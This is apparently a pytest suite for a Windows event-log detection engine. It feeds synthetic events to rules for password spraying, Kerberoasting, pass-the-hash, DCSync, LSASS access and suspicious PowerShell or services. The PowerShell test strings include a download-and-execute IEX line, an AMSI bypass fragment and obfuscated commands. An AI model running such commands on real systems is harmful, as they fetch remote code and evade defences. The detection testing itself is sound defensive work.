"""Every built-in rule: at least one event set that must fire and one that must not."""

from __future__ import annotations

from functools import cache
from pathlib import Path

import pytest

from tests.conftest import make_event
from vigil.engine import Engine
from vigil.models import Detection, Event
from vigil.parsing import read_path
from vigil.rules import BUILTIN_DIR, Rule, load_rule_file


@cache
def builtin(rule_id: str) -> Rule:
    return load_rule_file(BUILTIN_DIR / f"{rule_id}.yml")


def fire(rule_id: str, events: list[Event]) -> list[Detection]:
    engine = Engine([builtin(rule_id)])
    for event in events:
        engine.feed(event)
    return engine.finish()


# --------------------------------------------------------------------------- password-spraying


def logon_failure(user: str, seconds: float, ip: str = "10.0.0.66") -> Event:
    return make_event(
        4625, seconds=seconds, TargetUserName=user, IpAddress=ip, LogonType=3, Status="0xc000006d"
    )


def kerberos_preauth_failure(user: str, seconds: float, ip: str = "10.0.0.66") -> Event:
    return make_event(
        4771, seconds=seconds, TargetUserName=user, IpAddress=f"::ffff:{ip}", Status="0x18"
    )


def test_spraying_fires_on_many_accounts_from_one_ip():
    events = [
        logon_failure(u, i * 10) for i, u in enumerate(["alice", "bob", "carol", "dave", "erin"])
    ]
    hits = fire("password-spraying", events)
    assert len(hits) == 1
    assert hits[0].group == {"source_ip": "10.0.0.66"}


def test_spraying_counts_kerberos_failures_too():
    events = [kerberos_preauth_failure(u, i) for i, u in enumerate(["a", "b", "c"])]
    events += [
        make_event(4768, seconds=5, TargetUserName=u, IpAddress="::ffff:10.0.0.66", Status="0x6")
        for u in "de"
    ]
    assert len(fire("password-spraying", events)) == 1


def test_spraying_ignores_successful_tgt_requests():
    events = [
        make_event(4768, seconds=i, TargetUserName=f"u{i}", IpAddress="10.0.0.66", Status="0x0")
        for i in range(10)
    ]
    assert fire("password-spraying", events) == []


def test_spraying_ignores_one_account_failing_repeatedly():
    assert fire("password-spraying", [logon_failure("alice", i) for i in range(20)]) == []


def test_spraying_ignores_slow_low_volume_failures():
    events = [
        logon_failure(u, i * 120) for i, u in enumerate(["a", "b", "c", "d", "e"])
    ]  # 8 min span
    assert fire("password-spraying", events) == []


# ----------------------------------------------------------------- brute-force-single-account


def test_brute_force_fires_on_repeated_failures_for_one_account():
    hits = fire("brute-force-single-account", [logon_failure("alice", i * 5) for i in range(10)])
    assert len(hits) == 1
    assert hits[0].group == {"source_ip": "10.0.0.66", "target_user": "alice"}


def test_brute_force_ignores_a_few_typos():
    assert (
        fire("brute-force-single-account", [logon_failure("alice", i * 5) for i in range(4)]) == []
    )


# --------------------------------------------------------------------------- kerberoasting-rc4


def tgs(
    service: str, enc: str = "0x17", user: str = "alice@CORP.LOCAL", status: str = "0x0"
) -> Event:
    return make_event(
        4769,
        TargetUserName=user,
        ServiceName=service,
        TicketEncryptionType=enc,
        Status=status,
        IpAddress="::ffff:10.0.0.66",
    )


def test_kerberoasting_fires_on_rc4_ticket_for_a_service_account():
    hits = fire("kerberoasting-rc4", [tgs("svc_sql")])
    assert len(hits) == 1
    assert "TicketEncryptionType = 0x17" in hits[0].reasons


@pytest.mark.parametrize(
    "event",
    [
        tgs("svc_sql", enc="0x12"),  # AES256: normal
        tgs("krbtgt"),
        tgs("krbtgt/CORP.LOCAL"),
        tgs("FILESRV01$"),  # computer account service
        tgs("svc_sql", user="WS01$@CORP.LOCAL"),  # requested by a computer
        tgs("svc_sql", status="0x1b"),  # request failed, no ticket issued
    ],
)
def test_kerberoasting_ignores(event):
    assert fire("kerberoasting-rc4", [event]) == []


# --------------------------------------------------------------------------- asrep-roasting


def tgt(preauth: str, user: str = "legacy_svc", status: str = "0x0") -> Event:
    return make_event(
        4768, TargetUserName=user, PreAuthType=preauth, Status=status, TicketEncryptionType="0x17"
    )


def test_asrep_fires_when_preauth_is_disabled():
    assert len(fire("asrep-roasting", [tgt("0")])) == 1


@pytest.mark.parametrize("event", [tgt("2"), tgt("0", status="0x6"), tgt("0", user="WS01$")])
def test_asrep_ignores(event):
    assert fire("asrep-roasting", [event]) == []


# --------------------------------------------------------------------------- pass-the-hash-seclogo


def logon(logon_type: int, process: str) -> Event:
    return make_event(
        4624,
        TargetUserName="alice",
        LogonType=logon_type,
        LogonProcessName=process,
        AuthenticationPackageName="Negotiate",
    )


def test_pth_fires_on_type_9_seclogo():
    assert len(fire("pass-the-hash-seclogo", [logon(9, "seclogo")])) == 1


@pytest.mark.parametrize("event", [logon(9, "Advapi  "), logon(3, "NtLmSsp "), logon(2, "User32 ")])
def test_pth_ignores(event):
    assert fire("pass-the-hash-seclogo", [event]) == []


@pytest.mark.parametrize(
    ("outbound", "shown"),
    [
        # Invoke_TokenDuplication_UAC_Bypass4624.evtx really logs user "l", domain "o":
        # placeholder credentials. A one-character value must come through whole.
        ("l", "IEUser -> network as l"),
        ("MalseclogonUser", "IEUser -> network as MalseclogonUser"),
        ("-", "IEUser -> network as (not logged)"),
    ],
)
def test_pth_details_show_the_outbound_user_unchanged(outbound: str, shown: str):
    event = make_event(
        4624,
        SubjectUserName="IEUser",
        TargetUserName="IEUser",
        LogonType=9,
        LogonProcessName="seclogo",
        TargetOutboundUserName=outbound,
        TargetOutboundDomainName="o",
    )
    [detection] = fire("pass-the-hash-seclogo", [event])
    assert detection.details == shown


# ------------------------------------------------ account-created-added-to-privileged-group

SYSMON = "Microsoft-Windows-Sysmon/Operational"
NEW_SID = "S-1-5-21-1-2-3-1110"
ADMINS = "S-1-5-32-544"
DOMAIN_ADMINS = "S-1-5-21-1-2-3-512"


def account_created(sid: str = NEW_SID, seconds: float = 0) -> Event:
    return make_event(4720, seconds=seconds, TargetUserName="backdoor", TargetSid=sid)


def group_add(
    group_sid: str,
    member_sid: str = NEW_SID,
    event_id: int = 4732,
    seconds: float = 60,
    name: str = "x",
) -> Event:
    return make_event(
        event_id, seconds=seconds, TargetSid=group_sid, TargetUserName=name, MemberSid=member_sid
    )


@pytest.mark.parametrize(
    "then",
    [
        group_add(ADMINS),
        group_add(DOMAIN_ADMINS, event_id=4728),
        group_add("S-1-5-21-1-2-3-519", event_id=4756),  # Enterprise Admins
        group_add("S-1-5-21-1-2-3-1201", event_id=4732, name="DnsAdmins"),
    ],
)
def test_new_account_added_to_privileged_group_fires(then):
    hits = fire("account-created-added-to-privileged-group", [account_created(), then])
    assert len(hits) == 1
    assert [e.event_id for e in hits[0].events] == [4720, then.event_id]


@pytest.mark.parametrize(
    "events",
    [
        [account_created(), group_add("S-1-5-32-545")],  # Users: not privileged
        [account_created(), group_add(ADMINS, member_sid="S-1-5-21-1-2-3-9999")],  # other account
        [group_add(ADMINS, seconds=0), account_created(seconds=60)],  # wrong order
        [account_created(), group_add(ADMINS, seconds=25 * 3600)],  # outside 24h
        [group_add(ADMINS)],  # no account creation
    ],
)
def test_new_account_added_to_privileged_group_ignores(events):
    assert fire("account-created-added-to-privileged-group", events) == []


# ----------------------------------------------------------------- privileged-group-member-added


@pytest.mark.parametrize(
    "event", [group_add(ADMINS, "S-1-5-21-1-2-3-501"), group_add(DOMAIN_ADMINS, event_id=4728)]
)
def test_privileged_group_member_added_fires(event):
    assert len(fire("privileged-group-member-added", [event])) == 1


@pytest.mark.parametrize(
    "event",
    [
        group_add("S-1-5-32-545"),  # Users
        group_add("S-1-5-21-1-2-3-513", event_id=4728),  # Domain Users
        group_add("S-1-5-21-1-2-3-512", event_id=4729),  # member *removed*
    ],
)
def test_privileged_group_member_added_ignores(event):
    assert fire("privileged-group-member-added", [event]) == []


# --------------------------------------------------------------------------- event-log-cleared

EVENTLOG = "Microsoft-Windows-Eventlog"


@pytest.mark.parametrize(
    "event",
    [
        make_event(1102, "Security", provider=EVENTLOG, SubjectUserName="admin"),
        make_event(104, "System", provider=EVENTLOG, SubjectUserName="admin", Channel="System"),
    ],
)
def test_log_cleared_fires(event):
    hits = fire("event-log-cleared", [event])
    assert len(hits) == 1
    assert hits[0].severity.label == "low"


@pytest.mark.parametrize(
    "event",
    [
        make_event(1100, "Security", provider=EVENTLOG),  # event logging service shut down
        make_event(104, "Application", provider="SomeApp"),  # unrelated app event 104
        make_event(1102, "Security", provider="Microsoft-Windows-Security-Auditing"),
    ],
)
def test_log_cleared_ignores(event):
    assert fire("event-log-cleared", [event]) == []


# --------------------------------------------------------------------------- scheduled-task-created


def test_scheduled_task_created_fires():
    hits = fire("scheduled-task-created", [make_event(4698, TaskName=r"\Updater")])
    assert len(hits) == 1


@pytest.mark.parametrize("event_id", [4699, 4700, 4702])  # deleted, enabled, updated
def test_scheduled_task_created_ignores(event_id):
    assert fire("scheduled-task-created", [make_event(event_id, TaskName=r"\Updater")]) == []


# --------------------------------------------------------------------------- services

GOOD_SERVICE = r'"C:\Program Files\Vendor\agent.exe" -service'


@pytest.mark.parametrize(
    "event",
    [
        make_event(7045, "System", ServiceName="agent", ImagePath=GOOD_SERVICE),
        make_event(4697, "Security", ServiceName="agent", ServiceFileName=GOOD_SERVICE),
    ],
)
def test_service_installed_fires(event):
    assert len(fire("service-installed", [event])) == 1


@pytest.mark.parametrize(
    "event",
    [
        make_event(7036, "System", param1="agent", param2="running"),  # state change
        make_event(7045, "Security", ImagePath=GOOD_SERVICE),  # wrong channel for 7045
    ],
)
def test_service_installed_ignores(event):
    assert fire("service-installed", [event]) == []


@pytest.mark.parametrize(
    "event",
    [
        make_event(7045, "System", ImagePath=r"%COMSPEC% /c echo x > \\.\pipe\evil"),
        make_event(7045, "System", ImagePath="cmd.exe"),
        make_event(7045, "System", ImagePath=r"C:\Users\Public\svc.exe"),
        make_event(4697, "Security", ServiceFileName="powershell -nop -w hidden -c ..."),
    ],
)
def test_suspicious_service_fires(event):
    assert len(fire("service-installed-suspicious-command", [event])) == 1


@pytest.mark.parametrize(
    "event",
    [
        make_event(7045, "System", ImagePath=GOOD_SERVICE),
        make_event(7045, "System", ImagePath=r"C:\Windows\system32\svchost.exe -k netsvcs"),
        # 4697's field is ServiceFileName; an ImagePath on it is not looked at
        make_event(4697, "Security", ImagePath="cmd.exe", ServiceFileName=GOOD_SERVICE),
    ],
)
def test_suspicious_service_ignores(event):
    assert fire("service-installed-suspicious-command", [event]) == []


# --------------------------------------------------------------------------- powershell

PS = "Microsoft-Windows-PowerShell/Operational"


def script(text: str) -> Event:
    return make_event(4104, PS, ScriptBlockText=text, MessageNumber=1, MessageTotal=1)


@pytest.mark.parametrize(
    "text",
    [
        "IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.66/a.ps1')",
        "$b = [Convert]::FromBase64String($payload)",
        "powershell -enc SQBFAFgA",
        "[Reflection.Assembly]::Load($bytes)",
        "$m = $t.GetMethod('MiniDumpWriteDump')",
        "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')",
        "&('ne'+'w-'+'it'+'em') ('a'+'b'+'c'+'d'+'e'+'f'+'g'+'h'+'i'+'j'+'k')",
        "[Net.ServicePointManager]::\"SecURi`T`ypRO`T`oCOL\" = 'tls12'",
    ],
)
def test_powershell_fires(text):
    assert len(fire("suspicious-powershell-scriptblock", [script(text)])) == 1


@pytest.mark.parametrize(
    "text",
    [
        "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5",
        "Get-Content log.txt -Encoding UTF8",  # -Encoding is not -enc
        "Start-Process iexplore.exe",  # iex inside a word
        'Write-Host "Name`tValue`n"',  # normal escape characters
        "$path = 'C:\\' + 'temp'",  # a single string concatenation
    ],
)
def test_powershell_ignores(text):
    assert fire("suspicious-powershell-scriptblock", [script(text)]) == []


def test_powershell_needs_the_powershell_channel():
    event = make_event(4104, "Security", ScriptBlockText="IEX $x")
    assert fire("suspicious-powershell-scriptblock", [event]) == []


# --------------------------------------------------------------------------- lsass


def access(source: str, access_mask: str, target: str = r"C:\Windows\system32\lsass.exe") -> Event:
    return make_event(10, SYSMON, SourceImage=source, TargetImage=target, GrantedAccess=access_mask)


@pytest.mark.parametrize(
    "event",
    [
        access(r"C:\Users\bob\mimikatz.exe", "0x1010"),
        access(r"C:\Tools\procdump64.exe", "0x1FFFFF"),  # case-insensitive hex
        access(r"C:\Users\Public\services.exe", "0x1fffff"),  # renamed copy, wrong folder
    ],
)
def test_lsass_access_fires(event):
    assert len(fire("lsass-memory-access", [event])) == 1


@pytest.mark.parametrize(
    "event",
    [
        access(r"C:\Windows\system32\services.exe", "0x1fffff"),  # excluded by full path
        access(r"C:\Windows\system32\wininit.exe", "0x1fffff"),
        access(r"C:\Tools\tool.exe", "0x1000"),  # query limited info only
        access(r"C:\Tools\tool.exe", "0x1fffff", target=r"C:\Windows\system32\notepad.exe"),
    ],
)
def test_lsass_access_ignores(event):
    assert fire("lsass-memory-access", [event]) == []


# --------------------------------------------------------------------------- dcsync

GET_CHANGES_ALL = (
    "%%7688\r\n\t\t{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}"
    "\r\n\t{19195a5b-6da0-11d0-afd3-00c04fd930c9}"
)


def test_dcsync_fires_for_a_user_account():
    event = make_event(4662, SubjectUserName="bob", Properties=GET_CHANGES_ALL, AccessMask="0x100")
    hits = fire("dcsync", [event])
    assert len(hits) == 1
    assert hits[0].severity.label == "critical"


@pytest.mark.parametrize(
    "event",
    [
        make_event(4662, SubjectUserName="DC01$", Properties=GET_CHANGES_ALL),  # a real DC
        make_event(
            4662,
            SubjectUserName="bob",
            Properties="%%1537\r\n\t{bf967a92-0de6-11d0-a285-00aa003049e2}",
        ),
    ],
)
def test_dcsync_ignores(event):
    assert fire("dcsync", [event]) == []


# --------------------------------------------------------------------------- office-spawning-shell

WORD = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
EXCEL = r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE"


@pytest.mark.parametrize(
    "event",
    [
        make_event(1, SYSMON, ParentImage=WORD, Image=r"C:\Windows\System32\cmd.exe"),
        make_event(
            1,
            SYSMON,
            ParentImage=EXCEL,
            Image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        ),
        # Security 4688 uses different field names; normalisation makes the rule work on both
        make_event(
            4688,
            "Security",
            ParentProcessName=EXCEL,
            NewProcessName=r"C:\Windows\System32\mshta.exe",
        ),
    ],
)
def test_office_spawning_shell_fires(event):
    assert len(fire("office-spawning-shell", [event])) == 1


@pytest.mark.parametrize(
    "event",
    [
        make_event(1, SYSMON, ParentImage=WORD, Image=r"C:\Windows\splwow64.exe"),  # printing
        make_event(
            1, SYSMON, ParentImage=r"C:\Windows\explorer.exe", Image=r"C:\Windows\System32\cmd.exe"
        ),
        make_event(1, "Application", ParentImage=WORD, Image=r"C:\Windows\System32\cmd.exe"),
    ],
)
def test_office_spawning_shell_ignores(event):
    assert fire("office-spawning-shell", [event]) == []


# --------------------------------------------------------------------------- run-key-persistence

RUN = r"HKU\S-1-5-21-1-2-3-1000\Software\Microsoft\Windows\CurrentVersion"


@pytest.mark.parametrize(
    "key",
    [
        RUN + r"\Run\Updater",
        RUN + r"\RunOnce\NextRun",
        r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx\0001\Depend\1",
        r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run\x",
    ],
)
def test_run_key_fires(key):
    event = make_event(13, SYSMON, EventType="SetValue", TargetObject=key, Details="C:\\evil.exe")
    assert len(fire("run-key-persistence", [event])) == 1


@pytest.mark.parametrize(
    "key",
    [
        RUN + r"\Explorer\RunMRU\a",  # Run dialog history
        RUN + r"\Runtime\Setting",  # starts with "Run" but is not the Run key
        r"HKLM\System\CurrentControlSet\Services\x\ImagePath",
    ],
)
def test_run_key_ignores(key):
    event = make_event(13, SYSMON, EventType="SetValue", TargetObject=key, Details="x")
    assert fire("run-key-persistence", [event]) == []


# --------------------------------------------------------------------------- real samples


@pytest.mark.samples
@pytest.mark.parametrize(
    ("rule_id", "sample"),
    [
        ("password-spraying", "kerberos_pwd_spray_4771.evtx"),
        ("pass-the-hash-seclogo", "LM_4624_mimikatz_sekurlsa_pth_source_machine.evtx"),
    ],
)
def test_rule_fires_on_attack_sample(samples_dir: Path, rule_id: str, sample: str):
    path = next(samples_dir.rglob(sample))
    hits = fire(rule_id, list(read_path(path, keep_raw=True)))
    assert hits, f"{rule_id} did not fire on {sample}"
    assert all(e.raw is not None for d in hits for e in d.events)
